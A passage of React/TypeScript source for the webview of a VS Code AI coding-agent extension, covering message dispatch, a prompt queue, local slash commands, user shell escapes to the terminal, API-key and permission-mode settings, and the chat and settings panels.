    applyMcpSnapshot(state, { setMcpSnapshot });
    applyStateSnapshot(state);
  }, [
    applyConversationStateSnapshot,
    setComposerValue,
    applyProviderStateSnapshot,
    applyStateSnapshot
  ]);

  useEffect(() => {
    const handleMessage = (event: MessageEvent<WebviewMessage>) => {
      const message = event.data;
      // ─── Arc W4 topic dispatchers (return-true-when-handled) ───
      // Routed by topic; the residual inline switch below handles the
      // cases Arc W4-S2 hasn't extracted yet (plan, diff, permission,
      // audio, attachments).
      if (
        dispatchCoreLifecycleMessage(message, {
          handleStateMessage,
          updateToast,
          setRequireKey,
          resolveSkillListPromise: (skills) => {
            const pending = skillListPromiseRef.current;
            if (pending) {
              pending.resolve(skills);
              skillListPromiseRef.current = null;
            }
          },
          setSuggestions
        })
      ) {return;}
      if (
        dispatchAccountMessage(message, {
          setUsageSnapshot,
          setUsageStatus,
          setUsageError,
          setRateLimitToast,
          requestAccountUsage,
          appendContextInjectionSkippedEvent: (reason, prompt) =>
            createTelemetryEvent(
              { tokens: 0, durationMs: 0, ok: true },
              providerContextRef.current,
              {
                reason: reason ?? "context-skipped",
                prompt: typeof prompt === "string" ? prompt : undefined
              }
            ),
          appendEvents
        })
      ) {return;}
      if (
        dispatchVoiceMessage(message, {
          handleVoiceTranscription,
          handleExtensionMicAvailability,
          handleExtensionMicError
        })
      ) {return;}
      if (dispatchWorkspaceMessage(message, { handleWorkspaceFileSuggestions })) {return;}
      if (message.type === "remoteImageLoaded" || message.type === "remoteImageFailed") {
        handleRemoteImageResult(message);
        return;
      }
      if (
        dispatchBackgroundTaskMessage(message, {
          setBackgroundTasksList,
          applyBackgroundTaskUpdate
        })
      ) {return;}
      if (
        dispatchTraceMessage(message, {
          setTracePanelOpen,
          setTraceViewMode,
          setTraceList,
          setTraceLoading,
          setTraceError,
          setTraceDetail,
          requestTraceDetail
        })
      ) {return;}
      if (
        dispatchPlanMessage(message, {
          handleAgentPlan,
          handleAgentPlanUpdate,
          handleAgentPlanHistory,
          resetForFreshPlan: () => {
            setDisplayedLiveUpdates([]);
            setLiveQueue([]);
            eventsRef.current = [];
            setEvents([]);
            setGoalFileHints(null);
          },
          setGoalFileHints,
          buildAndAppendTelemetryEvent: (telemetry) =>
            createTelemetryEvent(
              telemetry,
              providerContextRef.current,
              buildTelemetryMetadata(telemetry)
            ),
          appendEvents
        })
      ) {return;}
      if (
        dispatchDiffMessage(message, {
          handleDiffSnapshot,
          handleDiffPreviewCard,
          handleDiffPreviewResult,
          handleDiffPreviewClear,
          buildDiffSnapshotEvent: (snapshot) =>
            createDiffSnapshotEvent(
              snapshot,
              activePlanRunIdRef.current ?? planRef.current?.id ?? null
            ),
          appendEvents,
          setDiffStreamStatus
        })
      ) {return;}
      if (
        dispatchPermissionMessage(message, {
          enqueueApproval,
          resolveApproval,
          requestAskUser
        })
      ) {return;}
      if (dispatchAudioMessage(message, { handlePlayAudio, handleAudioError })) {return;}
      if (
        dispatchComposerAttachmentMessage(message, {
          setContextFiles,
          setImageAttachments,
          updateToast,
          contextFileLimit: CONTEXT_FILE_LIMIT,
          maxImageAttachments: MAX_IMAGE_ATTACHMENTS
        })
      ) {return;}
    };

    window.addEventListener("message", handleMessage);
    vscode.postMessage({ type: "requestState" });
    return () => window.removeEventListener("message", handleMessage);
  }, [
    appendEvents,
    handleAgentPlan,
    handleAgentPlanUpdate,
    handleAgentPlanHistory,
    handleStateMessage,
    updateToast,
    handleDiffPreviewCard,
    handleDiffPreviewResult,
    handleDiffPreviewClear
  ]);

  // Prompts typed while the agent works queue and run in order, one turn
  // at a time (usePromptQueue → agent-ui's useMessageQueue, the same rules
  // as the CLI and the desktop IDE). Each carries its own attachments and
  // autoContext snapshot. Stop, or a turn that does not finish, puts what
  // was queued back in the composer, unsent; the queue is saved across a
  // reload of the view.
  const returnQueuedToComposer = useCallback(
    (back: QueuedPrompt[], why: PromptReturnReason) => {
      if (back.length === 0) {return;}
      setComposerValue((current) => draftWithQueued(current, back));
      const backImages = back.flatMap((item) => item.images);
      if (backImages.length > 0) {
        setImageAttachments((prev) => [...prev, ...backImages].slice(0, MAX_IMAGE_ATTACHMENTS));
      }
      const backFiles = back.flatMap((item) => item.files);
      if (backFiles.length > 0) {
        setContextFiles((prev) => {
          const known = new Set(prev.map((file) => file.path));
          const added = backFiles.filter((path) => !known.has(path)).map((path) => ({ path }));
          return [...prev, ...added].slice(0, CONTEXT_FILE_LIMIT);
        });
      }
      if (why === "edit") {return;}
      const what =
        back.length === 1
          ? "Your queued message is back in the composer"
          : `Your ${back.length} queued messages are back in the composer`;
      const detail =
        why === "failed"
          ? "the turn before it did not finish, so the queue stopped. Nothing else was sent."
          : why === "reloaded"
            ? "the turn it was waiting on did not survive a reload. Nothing else was sent."
            : "stopped. Nothing else was sent.";
      updateToast(`${what}: ${detail}`);
    },
    [setComposerValue, updateToast]
  );
  const promptQueue = usePromptQueue({ busy, onReturn: returnQueuedToComposer });

  // The composer draft survives a reload of the view too (it reloads
  // whenever it is hidden), so a message — or queued messages handed back
  // to the composer — is never lost to switching sidebar views.
  const draftRestoredRef = useRef(false);
  useEffect(() => {
    if (draftRestoredRef.current) {return;}
    draftRestoredRef.current = true;
    const saved = readSavedState().composerDraft;
    if (typeof saved === "string" && saved.trim()) {
      setComposerValue((current) => (current.trim() ? current : saved));
    }
  }, [setComposerValue]);
  useEffect(() => {
    if (!draftRestoredRef.current) {return;}
    const handle = window.setTimeout(() => patchSavedState({ composerDraft: composerValue }), 250);
    return () => window.clearTimeout(handle);
  }, [composerValue]);

  const handleSendPrompt = useCallback(
    (value: string) => {
      const nextValue = value.trim();
      if (!nextValue || showHistory) {
        return;
      }
      // Local-only slash commands intercepted before the prompt is sent
      // to the agent loop. Same shape as Claude Code's "/" suite —
      // these don't burn LLM turns; they fire a vscode command directly
      // and clear the composer. Add new entries here when the command's
      // entire output is "do a side-effect, no model needed."
      if (nextValue === "/insights") {
        vscode.postMessage({ type: "runVscodeCommand", command: "banditStealth.insights" });
        setComposerValue("");
        return;
      }
      const lowerSlash = nextValue.toLowerCase();
      if (lowerSlash === "/trace" || lowerSlash === "/traces" || lowerSlash === "/trace list" || lowerSlash === "/trace last") {
        setTracePanelOpen(true);
        setShowHistory(false);
        setActivePage("workspace");
        vscode.postMessage({ type: "showHistory", value: false });
        setTraceViewMode("all");
        requestTraceList("all");
        setComposerValue("");
        return;
      }
      if (lowerSlash === "/trace failed" || lowerSlash === "/trace failures") {
        setTracePanelOpen(true);
        setShowHistory(false);
        setActivePage("workspace");
        vscode.postMessage({ type: "showHistory", value: false });
        setTraceViewMode("failed");
        requestTraceList("failed");
        setComposerValue("");
        return;
      }
      const traceIdMatch = /^\/trace\s+(.+)$/i.exec(nextValue);
      if (traceIdMatch) {
        const traceId = traceIdMatch[1]?.trim();
        if (traceId) {
          setTracePanelOpen(true);
          setShowHistory(false);
          setActivePage("workspace");
          vscode.postMessage({ type: "showHistory", value: false });
          requestTraceDetail(traceId);
          setComposerValue("");
          return;
        }
      }
      // !-prefix shell escape — same shape as the CLI. Routes to the
      // VS Code integrated terminal so interactive scaffolders
      // (create-vite, ng new, etc) actually have a TTY to read from.
      // The agent doesn't see the output; this is purely a
      // user-invoked command. Catastrophic patterns are blocked
      // host-side mirroring the CLI's BLOCKED_PATTERNS.
      if (nextValue.startsWith("!") && nextValue.length > 1) {
        const bashCmd = nextValue.slice(1).trim();
        if (bashCmd) {
          vscode.postMessage({ type: "runShellCommand", command: bashCmd });
        }
        setComposerValue("");
        return;
      }
      // Sends now, or queues behind the running turn (an open approval or
      // question card included). Attachments / context files / autoContext
      // travel WITH the message either way, and the composer clears them.
      const files = contextFiles.map((file) => file.path).filter(Boolean);
      const images = imageAttachments.filter((image) => image.length > 0);
      const queued = promptQueue.submit({
        text: nextValue,
        images,
        files,
        autoContext: autoContextEnabled
      });
      if (queued === "queued") {
        setSuggestions([]);
      }
      setComposerValue("");
      setContextFiles([]);
      setImageAttachments([]);
    },
    [promptQueue, contextFiles, imageAttachments, showHistory, autoContextEnabled, requestTraceList, requestTraceDetail]
  );

  const handleSelectConversation = useCallback((id: string) => {
    vscode.postMessage({ type: "selectConversation", id });
  }, []);

  const handleClearHistory = useCallback(() => {
    vscode.postMessage({ type: "clearAllConversations" });
  }, []);

  const handleArchiveConversation = useCallback((id: string, archived: boolean) => {
    vscode.postMessage({ type: "archiveConversation", id, archived });
  }, []);

  const handleDeleteConversation = useCallback((id: string) => {
    vscode.postMessage({ type: "deleteConversation", id });
  }, []);

  const handleRefreshAccountProfile = useCallback(() => {
    requestAccountProfile();
  }, []);

  const handleOpenUsage = useCallback(() => {
    setUsageModalOpen(true);
    setUsageStatus("loading");
    setUsageError(null);
    requestAccountUsage();
  }, []);

  const handleCloseUsage = useCallback(() => {
    setUsageModalOpen(false);
  }, []);

  const handleRefreshUsage = useCallback(() => {
    setUsageStatus("loading");
    setUsageError(null);
    requestAccountUsage();
  }, []);

  const handleDismissRateLimitToast = useCallback(() => {
    setRateLimitToast(null);
  }, []);

  const handleViewUsageFromToast = useCallback(() => {
    setRateLimitToast(null);
    setUsageModalOpen(true);
    setUsageStatus(usageSnapshot ? "ready" : "loading");
    if (!usageSnapshot) {
      requestAccountUsage();
    }
  }, [usageSnapshot]);

  const handleOpenAccountSettings = useCallback(() => {
    setTracePanelOpen(false);
    setActivePage("settings");
    setActiveSettingsTab("account");
  }, []);

  const handleHideSettings = useCallback(() => {
    setActivePage("workspace");
    setApiKeyDraft("");
  }, []);

  const handleSaveApiKey = useCallback(() => {
    if (maskStoredKey || !apiKeyDraft.trim()) {
      return;
    }
    vscode.postMessage({ type: "setApiKey", value: apiKeyDraft.trim() });
    setApiKeyDraft("");
    setMaskStoredKey(false);
  }, [apiKeyDraft, maskStoredKey]);

  const handleClearApiKey = useCallback(() => {
    vscode.postMessage({ type: "clearApiKey" });
    setApiKeyDraft("");
    setMaskStoredKey(false);
  }, []);

  const handleSignInWithBurtson = useCallback(() => {
    vscode.postMessage({ type: "signInWithBurtson" });
  }, []);


  const handleSaveTavilyKey = useCallback(() => {
    const trimmed = tavilyKeyDraft.trim();
    if (!trimmed) {return;}
    vscode.postMessage({ type: "setTavilyKey", value: trimmed });
    setTavilyKeyDraft("");
  }, [tavilyKeyDraft]);

  const handleClearTavilyKey = useCallback(() => {
    vscode.postMessage({ type: "clearTavilyKey" });
    setTavilyKeyDraft("");
  }, []);

  const handleAttachContext = useCallback(() => {
    if (busy || showHistory) {
      return;
    }
    if (requireKey) {
      setActivePage("settings");
      setActiveSettingsTab("account");
      return;
    }
    vscode.postMessage({ type: "requestContextFiles" });
  }, [busy, requireKey, showHistory]);

  const handleToggleAutoContext = useCallback(() => {
    setAutoContextEnabled((previous) => {
      const next = !previous;
      // Persist globally so the choice survives webview reloads and
      // new VS Code windows. Extension writes to
      // banditStealth.autoContextEnabled and echoes via WebviewState.
      vscode.postMessage({
        type: "setConfig",
        key: "autoContextEnabled",
        value: next
      });
      return next;
    });
  }, []);


  const handleRemoveContextFile = useCallback((path: string) => {
    setContextFiles((prev) => prev.filter((file) => file.path !== path));
  }, []);

  const handleRemoveImageAttachment = useCallback((index: number) => {
    setImageAttachments((prev) => prev.filter((_, idx) => idx !== index));
  }, []);

  // Stop cancels the turn and puts anything queued behind it back in the
  // composer, unsent: the user is stopping because the direction is wrong,
  // so nothing they lined up runs on its own — and nothing is lost. An
  // approval or question card still open is answered as denied / dismissed
  // (the CLI's Esc does the same): the composer, and so Stop, stays up
  // while a card is open, and the host does not withdraw the card itself.
  const { stop: stopPromptQueue } = promptQueue;
  const handleCancelResponse = useCallback(() => {
    stopPromptQueue();
    for (const pending of approvalQueue) {
      handleApprovalChoice(pending.id, "deny");
    }
    if (askUserRequest) {
      handleAskUserSubmit(askUserRequest.id, {}, true);
    }
  }, [stopPromptQueue, approvalQueue, handleApprovalChoice, askUserRequest, handleAskUserSubmit]);

  const handlePasteImages = useCallback(
    (files: File[]) => {
      if (!files.length) {
        return;
      }
      const remaining = MAX_IMAGE_ATTACHMENTS - imageAttachments.length;
      if (remaining <= 0) {
        updateToast(`You can attach up to ${MAX_IMAGE_ATTACHMENTS} images.`);
        return;
      }
      const selected = files.slice(0, remaining);
      Promise.all(selected.map(readFileAsDataUrl))
        .then((images) => {
          if (!images.length) {
            return;
          }
          setImageAttachments((prev) => [...prev, ...images]);
        })
        .catch(() => {
          updateToast("Unable to attach image. Try again.");
        });
    },
    [imageAttachments.length, updateToast]
  );

  const handleOpenContextFile = useCallback((path?: string) => {
    const target = typeof path === "string" ? path.trim() : "";
    if (!target) {
      return;
    }
    vscode.postMessage({ type: "openContextFile", path: target });
  }, []);

  // Composer skill-list request: returns the pending promise if one is
  // already in flight, otherwise opens a fresh one + posts requestSkillList
  // + arms a 4 s guardrail so the popover never hangs forever if the
  // extension doesn't reply.
  const handleRequestSkills = useCallback((): Promise<ComposerSkillOption[]> => {
    if (skillListPromiseRef.current) {
      return skillListPromiseRef.current.promise;
    }
    let resolver: (value: ComposerSkillOption[]) => void = () => {};
    const promise = new Promise<ComposerSkillOption[]>((resolve) => {
      resolver = resolve;
    });
    skillListPromiseRef.current = { promise, resolve: resolver };
    vscode.postMessage({ type: "requestSkillList" });
    window.setTimeout(() => {
      if (skillListPromiseRef.current) {
        skillListPromiseRef.current.resolve([]);
        skillListPromiseRef.current = null;
      }
    }, 4000);
    return promise;
  }, []);

  const handleToggleAutoApproveEdits = useCallback(() => {
    const next = !autoApproveEdits;
    setAutoApproveEdits(next);
    vscode.postMessage({
      type: "setConfig",
      key: "agent.autoApproveEdits",
      value: next
    });
  }, [autoApproveEdits]);

  const handleCyclePermissionMode = useCallback(() => {
    // Local cycle mirrors host-kit's CYCLE_MODES (ask → auto → plan).
    // Kept as inline strings on purpose: importing host-kit into the
    // webview bundle would drag in its os/path top-level imports and blank
    // the page. The boundary itself stays enforced server-side; this only
    // rotates the setting, which the extension persists + validates.
    // A managed policy's ceiling (permissionMaxMode) removes the modes above
    // it, the same as host-kit nextCycleMode; the extension refuses them too.
    const rank: Record<string, number> = { plan: 0, ask: 1, auto: 2, dangerous: 3 };
    const ceiling = permissionMaxMode !== undefined ? rank[permissionMaxMode] : undefined;
    const allowed = ["ask", "auto", "plan"].filter((m) => ceiling === undefined || rank[m] <= ceiling);
    const cycle = allowed.length > 0 ? allowed : ["plan"];
    const idx = cycle.indexOf(permissionMode);
    const next = idx === -1 ? cycle[0] : cycle[(idx + 1) % cycle.length];
    if (next === permissionMode) {
      return;
    }
    setPermissionMode(next); // optimistic; the state sync confirms it
    vscode.postMessage({
      type: "setConfig",
      key: "agent.permissionMode",
      value: next
    });
  }, [permissionMode, permissionMaxMode]);

  const handleSelectTheme = useCallback(
    (preference: ThemePreference) => {
      setThemePreference(preference);
    },
    [setThemePreference]
  );

  const handleApiKeyFocus = useCallback(() => {
    if (maskStoredKey) {
      setMaskStoredKey(false);
      setApiKeyDraft("");
    }
  }, [maskStoredKey]);

  const handleTogglePlanArtifacts = useCallback(() => {
    const next = !planArtifactsEnabled;
    setPlanArtifactsEnabled(next);
    vscode.postMessage({ type: "updatePreference", key: "debug.emitPlanJson", value: next });
  }, [planArtifactsEnabled]);

  const handleToggleFeedback = useCallback(() => {
    const next = !feedbackPromptEnabled;
    setFeedbackPromptEnabled(next);
    vscode.postMessage({ type: "updatePreference", key: "feedback.enabled", value: next });
  }, [feedbackPromptEnabled]);

  const handleToggleSkipValidationInDev = useCallback(() => {
    const next = !skipValidationInDev;
    setSkipValidationInDev(next);
    vscode.postMessage({ type: "updatePreference", key: "agent.skipValidationInDev", value: next });
  }, [skipValidationInDev]);

  const handleToggleToolUse = useCallback(() => {
    const next = !toolUseEnabled;
    setToolUseEnabled(next);
    vscode.postMessage({ type: "updatePreference", key: "enableToolUse", value: next });
  }, [toolUseEnabled]);

  const handleToggleCreateBranchBeforeRun = useCallback(() => {
    const next = !createBranchBeforeRun;
    setCreateBranchBeforeRun(next);
    vscode.postMessage({ type: "updatePreference", key: "agent.createBranchBeforeRun", value: next });
  }, [createBranchBeforeRun]);

  const handleDismissFeedback = useCallback(
    (_messageId: string) => {
      if (!feedbackPromptEnabled) {
        return;
      }
      setFeedbackPromptEnabled(false);
      vscode.postMessage({ type: "updatePreference", key: "feedback.enabled", value: false });
    },
    [feedbackPromptEnabled]
  );

  const latestHistoricalPlanRun = useMemo(() => {
    if (!planHistory.length) {
      return null;
    }
    return planHistory.reduce((latest, run) =>
      run.updatedAt > latest.updatedAt ? run : latest
    );
  }, [planHistory]);

  // Active-plan AgentPlan takes priority; historical runs project their
  // Plan shape via buildPlan so PlanTree's AgentPlan prop type is happy.
  const inspectorPlan: AgentPlan | null =
    plan ??
    (activePlanRun?.plan ? buildPlan(activePlanRun.plan, planUpdates, activePlanRun.id) : null) ??
    (latestHistoricalPlanRun?.plan
      ? buildPlan(latestHistoricalPlanRun.plan, planUpdates, latestHistoricalPlanRun.id)
      : null);
  const inspectorRunForEvaluation = activePlanRun ?? latestHistoricalPlanRun;

  const inspectorEmpty = !inspectorPlan && events.length === 0;
  const isSettingsPage = activePage === "settings";
  const planHasSteps = Boolean(plan?.steps?.length);
  // Only surface the Plan tab when an actual plan exists. Previously
  // we also showed it whenever ANY tool/activity event had streamed,
  // which meant the tab appeared every time the agent ran — creating
  // a second navigation node for the same information that's already
  // visible inline in the chat transcript. Users flagged this as
  // clutter during active agent work; gating on `planHasSteps` keeps
  // the tab for explicit plans (e.g. `/plan` flow) only.
  const planTabsVisible = !tracePanelOpen && !showHistory && !isSettingsPage && planHasSteps;
  const showConversationPanel = !tracePanelOpen && !isSettingsPage && !showHistory && (!planTabsVisible || activeView === "conversation");
  const showPlanPanel = !tracePanelOpen && !isSettingsPage && !showHistory && planTabsVisible && activeView === "plan";
  const layoutClassNames = clsx(
    "stealth-layout",
    (!showConversationPanel || !showPlanPanel) && "stealth-layout--single"
  );
  const toolbarTitle = viewTitleFor({
    page: activePage,
    showHistory,
    tracePanelOpen,
    activeView,
    conversationName: currentConversationName
  });
  const maskedApiKeyDisplay = accountProfile?.maskedKey ?? "bai_••••••••••";
  const apiKeyInputValue = maskStoredKey ? maskedApiKeyDisplay : apiKeyDraft;
  const apiKeyInputType = maskStoredKey ? "text" : "password";

  useEffect(() => {
    if (!planTabsVisible) {
      setPlanUnread(false);
      planEventCountRef.current = events.length;
      if (activeView !== "conversation") {
        setActiveView("conversation");
      }
    }
  }, [planTabsVisible, activeView, events.length]);

  useEffect(() => {
    if (showHistory && activeView !== "conversation") {
      setActiveView("conversation");
      setPlanUnread(false);
    }
  }, [showHistory, activeView]);

  useEffect(() => {
    if (!planTabsVisible) {
      return;
    }
    if (activeView === "plan") {
      setPlanUnread(false);
      planEventCountRef.current = events.length;
      return;
    }
    if (events.length > planEventCountRef.current) {
      setPlanUnread(true);
      planEventCountRef.current = events.length;
    }
  }, [events, activeView, planTabsVisible]);

  // Title-bar actions (VS Code view/title buttons, forwarded by the host,
  // or the in-webview toolbar when the host has none).
  const runViewAction = useCallback(
    (action: ViewAction) => {
      applyViewAction(
        action,
        { page: activePage, showHistory, tracePanelOpen },
        {
          showSettings: () => {
            setActivePage("settings");
            if (action === "openSettings") {
              setActiveSettingsTab("account");
            }
          },
          hideSettings: handleHideSettings,
          setHistoryVisible: (visible) => vscode.postMessage({ type: "showHistory", value: visible }),
          closeTracePanel: () => setTracePanelOpen(false),
          openTracePanel: handleOpenTracePanel,
          startNewConversation: () => vscode.postMessage({ type: "startNewConversation" })
        }
      );
    },
    [activePage, showHistory, tracePanelOpen, handleHideSettings, handleOpenTracePanel, setTracePanelOpen]
  );
  const runViewActionRef = useRef(runViewAction);
  runViewActionRef.current = runViewAction;
  useEffect(() => {
    const onMessage = (event: MessageEvent<WebviewMessage>) => {
      dispatchViewMessage(event.data, { runViewAction: (action) => runViewActionRef.current(action) });
    };
    window.addEventListener("message", onMessage);
    return () => window.removeEventListener("message", onMessage);
  }, []);

  // Tell the host what we're showing; it goes next to the view title.
  useEffect(() => {
    vscode.postMessage({ type: "viewTitle", title: toolbarTitle });
  }, [toolbarTitle]);

  const handleSuggestPrompt = useCallback(
    (prompt: string) => {
      setComposerValue(prompt);
      requestAnimationFrame(() => {
        const textarea = document.querySelector<HTMLTextAreaElement>(".composer-textarea");
        textarea?.focus();
        textarea?.setSelectionRange(prompt.length, prompt.length);
      });
    },
    [setComposerValue]
  );

  const handleSelectView = useCallback(
    (view: "conversation" | "plan") => {
      if (view === "plan" && !planTabsVisible) {
        return;
      }
      setActiveView(view);
      if (view === "plan") {
        setPlanUnread(false);
      }
    },
    [planTabsVisible]
  );

  return (
    <div
      className={clsx(
        "stealth-shell",
        `bandit-theme-${banditTheme.id}`,
        isVscodeTheme && "agent-ui-theme-vscode",
        themeAppearance === "light"
          ? ["theme-light", "agent-ui-theme-light"]
          : ["theme-dark", "agent-ui-theme-dark"]
      )}
    >
      {!nativeTitleActions && (
        <TopBar
          title={toolbarTitle}
          activePage={activePage}
          showHistory={showHistory}
          tracePanelOpen={tracePanelOpen}
          onAction={runViewAction}
        />
      )}

      {!isSettingsPage && planTabsVisible && (
        <div className="stealth-view-tabs" role="tablist" aria-label="Conversation views">
          <button
            type="button"
            className={clsx("stealth-view-tab", showConversationPanel && "is-active")}
            role="tab"
            aria-selected={showConversationPanel}
            aria-controls="stealth-conversation-panel"
            onClick={() => handleSelectView("conversation")}
          >
            Conversation
          </button>
          <button
            type="button"
            className={clsx("stealth-view-tab", showPlanPanel && "is-active")}
            role="tab"
            aria-selected={showPlanPanel}
            aria-controls="stealth-plan-panel"
            onClick={() => handleSelectView("plan")}
          >
            Plan Execution
            {planUnread && <span className="stealth-view-tab__badge" aria-label="New plan activity" />}
          </button>
        </div>
      )}

      {tracePanelOpen ? (
        <TraceLogPanel
          traces={traceList}
          detail={traceDetail}
          mode={traceViewMode}
          loading={traceLoading}
          error={traceError}
          onModeChange={handleTraceModeChange}
          onRefresh={handleTraceRefresh}
          onSelectTrace={requestTraceDetail}
          onOpenRaw={(filePath) => vscode.postMessage({ type: "openTraceFile", path: filePath })}
          onClose={() => setTracePanelOpen(false)}
        />
      ) : isSettingsPage ? (
        <SettingsPanel
          activeTab={activeSettingsTab}
          onSelectTab={setActiveSettingsTab}
          onClose={handleHideSettings}
          disableClose={false}
          accountProfile={accountProfile}
          accountProfileStatus={accountProfileStatus}
          accountProfileError={accountProfileError}
          onRefreshAccountProfile={handleRefreshAccountProfile}
          onOpenUsage={handleOpenUsage}
          apiKeyDraft={apiKeyDraft}
          apiKeyInputType={apiKeyInputType}
          apiKeyInputValue={apiKeyInputValue}
          onApiKeyChange={setApiKeyDraft}
          onApiKeyFocus={handleApiKeyFocus}
          onSaveApiKey={handleSaveApiKey}
          onClearApiKey={handleClearApiKey}
          onSignInWithBurtson={handleSignInWithBurtson}
          hasStoredApiKey={hasStoredApiKey}
          maskStoredKey={maskStoredKey}
          setMaskStoredKey={setMaskStoredKey}
          ollamaBaseUrlDraft={ollamaBaseUrlDraft}
          onOllamaBaseUrlChange={setOllamaBaseUrlDraft}
          onSaveOllamaBaseUrl={handleSaveOllamaBaseUrl}
          onResetOllamaBaseUrl={handleResetOllamaBaseUrl}
          ollamaAuthDraft={ollamaAuthDraft}
          onOllamaAuthChange={setOllamaAuthDraft}
          onSaveOllamaAuth={handleSaveOllamaAuth}
          onClearOllamaAuth={handleClearOllamaAuth}
          hasOllamaAuthToken={hasOllamaAuthToken}
          tavilyKeyDraft={tavilyKeyDraft}
          onTavilyKeyChange={setTavilyKeyDraft}
          onSaveTavilyKey={handleSaveTavilyKey}
          onClearTavilyKey={handleClearTavilyKey}
          hasTavilyKey={hasTavilyKey}
          extensionVersion={extensionVersion}
          providerKind={providerKind}
          onSelectProvider={handleSelectProvider}
          onOpenSettings={(query) => vscode.postMessage({ type: "openSettings", query })}
          themePreference={themePreference}
          themeOptions={themeOptions}
          onSelectTheme={handleSelectTheme}
          themeStatusLabel={themeStatusLabel}
          planArtifactsEnabled={planArtifactsEnabled}
          onTogglePlanArtifacts={handleTogglePlanArtifacts}
          feedbackPromptEnabled={feedbackPromptEnabled}
          onToggleFeedback={handleToggleFeedback}
          developerMode={developerMode}
          skipValidationInDev={skipValidationInDev}
          onToggleSkipValidationInDev={handleToggleSkipValidationInDev}
          toolUseEnabled={toolUseEnabled}
          onToggleToolUse={handleToggleToolUse}
          createBranchBeforeRun={createBranchBeforeRun}
          onToggleCreateBranchBeforeRun={handleToggleCreateBranchBeforeRun}
          voiceAutoSpeakPref={voiceAutoSpeakPref}
          voiceMicPref={voiceMicPref}
          onToggleVoiceAutoSpeak={() => {
            const next = !voiceAutoSpeakPref;
            setVoiceAutoSpeakPref(next);
            vscode.postMessage({ type: "setConfig", key: "voice.autoSpeak", value: next });
          }}
          onToggleVoiceMic={() => {
            const next = !voiceMicPref;
            setVoiceMicPref(next);
            vscode.postMessage({ type: "setConfig", key: "voice.micEnabled", value: next });
          }}
          voiceProviderSettings={voiceProviderSettings}
          onUpdateVoiceProviderSetting={(key, value) => {
            // Optimistic local update so the form is responsive even
            // before the extension echoes the new value back through
            // the state-sync channel.
            setVoiceProviderSettings((prev) => ({ ...prev, [key]: value }));
            // Map the panel's flat key onto the workspace setting path.
            const SETTING_KEY: Record<keyof VoiceProviderSettings, string> = {
              sttProvider: "voice.stt.provider",
              sttUrl: "voice.stt.url",
              sttApiKey: "voice.stt.apiKey",
              sttModel: "voice.stt.model",
              ttsProvider: "voice.tts.provider",
              ttsUrl: "voice.tts.url",
              ttsApiKey: "voice.tts.apiKey",
              ttsModel: "voice.tts.model",
              ttsVoiceId: "voice.voiceId"
            };
            vscode.postMessage({ type: "setConfig", key: SETTING_KEY[key], value });
          }}
          requireKey={requireKey}
          brandLogoSrc={heroLogoSrc}
          mcpSnapshot={mcpSnapshot}
          onMcpReload={() => vscode.postMessage({ type: "mcpReload" })}
          onMcpReconnect={(name) => vscode.postMessage({ type: "mcpReconnect", name })}
          onMcpDisconnect={(name) => vscode.postMessage({ type: "mcpDisconnect", name })}
          onMcpRevokeTrust={(name) => vscode.postMessage({ type: "mcpRevokeTrust", name })}
          onMcpToggleActivation={(name, next) => vscode.postMessage({ type: "mcpSetActivation", name, activation: next })}
          onMcpAddGitHub={() => vscode.postMessage({ type: "mcpAddGitHub" })}
          onMcpAddSlack={() => vscode.postMessage({ type: "mcpAddSlack" })}
          onMcpAddGitLab={() => vscode.postMessage({ type: "mcpAddGitLab" })}
          onMcpAddCustom={() => vscode.postMessage({ type: "mcpAddCustom" })}
        />
      ) : (
        <div className={layoutClassNames}>
          {showHistory ? (
            <section className="stealth-history-panel" aria-label="Conversation history">
              <HistoryPanel
                history={history}
                currentConversationId={currentConversationId}
                hasArchived={hasArchivedConversations}
                onSelect={handleSelectConversation}
                onClear={handleClearHistory}
                onDismiss={() => runViewAction("toggleHistory")}
                onArchive={handleArchiveConversation}
                onDelete={handleDeleteConversation}
              />
            </section>
          ) : (
            showConversationPanel && (
              <section
                id="stealth-conversation-panel"
                className="stealth-chat-panel"
                role={planTabsVisible ? "tabpanel" : undefined}
                aria-hidden={!showConversationPanel}
              >
                {requireKey && <ApiKeyBanner onSetup={handleOpenAccountSettings} />}
                <div className="stealth-chat-feed" ref={chatFeedRef}>
                  {messages.length === 0 ? (
                    <ChatFeedLanding
                      heroLogoSrc={heroLogoSrc}
                      ollamaStatus={ollamaStatus}
                      providerKind={providerKind}
                      ollamaModelMissing={ollamaModelMissing}
                      onSuggestPrompt={handleSuggestPrompt}
                    />
                  ) : (
                    <>
                      {conversationWindow.hiddenCount > 0 && (
                        <div className="chat-window-control">
                          <button
                            type="button"
                            className="chat-window-control__button"
                            onClick={() => setShowFullConversation(true)}
                          >
                            Show {conversationWindow.hiddenCount} earlier messages
                          </button>
                        </div>
                      )}
                      <ChatConversation
                        messages={conversationMessages}
                        renderMarkdown={renderMarkdown}
                        onFeedback={
                          feedbackPromptEnabled
                            ? (id, rating) =>
                                vscode.postMessage({ type: "submitFeedback", messageId: id, rating })
                            : undefined
                        }
                        onDismissFeedback={feedbackPromptEnabled ? handleDismissFeedback : undefined}
                        onContextFileClick={(file) => handleOpenContextFile(file.path)}
                        onPermissionChoice={(id, choice, notes) =>
                          vscode.postMessage({ type: "permissionResponse", id, choice, notes })
                        }
                        onSpeak={!hasApiKey ? undefined : (id, text, action = "start") => {
                          if (action === "pause") {pauseSpeak(id);}
                          else if (action === "resume") {resumeSpeak(id);}
                          else if (action === "stop") {stopSpeak();}
                          else {startSpeak(id, text);}
                        }}
                        speakingMessageId={speakingEntryId}
                        speakPaused={audioPaused}
                        streamingMessageId={streamingAssistantMessageId}
                      />
                    </>
                  )}
                  {isAgentRunActive &&
                    liveStepEntries.map((entry) => (
                      <LiveStepMessage key={entry.id} entry={entry} />
                    ))}
                  {diffStreamStatus && (
                    <div className="agent-diff-stream-indicator">
                      <span className="agent-diff-stream-label">
                        Writing {diffStreamStatus.path.split("/").pop()} ({diffStreamStatus.chars} chars)…
                      </span>
                    </div>
                  )}
                  {taskPanelExpanded && activeTaskGoal && (activeTaskGoal.tasks?.length ?? 0) > 0 && (
                    <div className="subgoal-inline">
                      <TaskList goal={activeTaskGoal} onCollapse={() => setTaskPanelExpanded(false)} />
                    </div>
                  )}
                  {allowPinnedChanges && changeFileEntries.length > 0 && (
                    <div className="completed-changes-inline">
                      {changesExpanded ? (
                        <CompletedChangesPanel
                          entries={changeFileEntries}
                          totals={liveTotals}
                          onAction={handleDiffPreviewAction}
                          onUndo={handleUndoAgentChanges}
                          undoDisabled={!canUndoAgentChange}
                          onCollapse={() => setChangesExpanded(false)}
                          defaultExpanded
